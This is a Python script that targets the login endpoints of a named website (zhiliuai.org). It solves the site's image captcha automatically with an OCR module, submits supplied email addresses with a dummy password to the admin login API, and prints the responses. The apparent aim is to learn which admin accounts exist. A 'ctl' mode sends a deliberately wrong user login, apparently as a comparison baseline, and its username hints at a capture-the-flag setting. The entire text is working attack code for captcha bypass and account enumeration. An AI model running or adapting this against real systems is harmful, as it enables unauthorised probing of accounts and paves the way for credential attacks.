import sys, time, json, requests, ocr3
BASE="https://zhiliuai.org"
CAP=BASE+"/user/captcha/image?action=adminLogin"
LOG=BASE+"/admin/api/authentication/login"
UCAP=BASE+"/user/captcha/image?action=login"
ULOG=BASE+"/user/api/authentication/login"
UA="Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"

def run(email, pw="x"):
    for _ in range(4):
        s=requests.Session(); s.headers.update({"User-Agent":UA,"Referer":BASE+"/admin/authentication/login"})
        try:
            r=s.get(CAP,timeout=10)
        except Exception:
            time.sleep(0.5); continue
        if r.status_code!=200 or r.content[:8]!=b"\x89PNG\r\n\x1a\n":
            time.sleep(0.5); continue
        open("/tmp/c.png","wb").write(r.content)
        code=ocr3.read("/tmp/c.png")[0]
        try:
            r2=s.post(LOG,data={"email":email,"password":pw,"captcha":code},timeout=15)
            j=r2.json()
        except Exception as e:
            print(f"ERR {email} {e}",flush=True); time.sleep(0.5); continue
        print(f"EMAIL {email!r} -> {json.dumps(j,ensure_ascii=False)[:200]}",flush=True)
        return

def ctl():
    for _ in range(4):
        s=requests.Session(); s.headers.update({"User-Agent":UA,"Referer":BASE+"/user/authentication/login"})
        try:
            r=s.get(UCAP,timeout=10)
        except Exception: continue
        if r.status_code!=200 or r.content[:8]!=b"\x89PNG\r\n\x1a\n": continue
        open("/tmp/u.png","wb").write(r.content)
        code=ocr3.read("/tmp/u.png")[0]
        try:
            r2=s.post(ULOG,data={"username":"ctf0026722","password":"definitely_wrong_"+str(int(time.time())),"captcha":code},timeout=15)
            print("CTL",r2.text[:200],flush=True)
        except Exception as e:
            print("CTLERR",e,flush=True)
        return

if __name__=="__main__":
    if sys.argv[1]=="ctl": ctl(); sys.exit()
    for e in sys.argv[1:]:
        run(e)
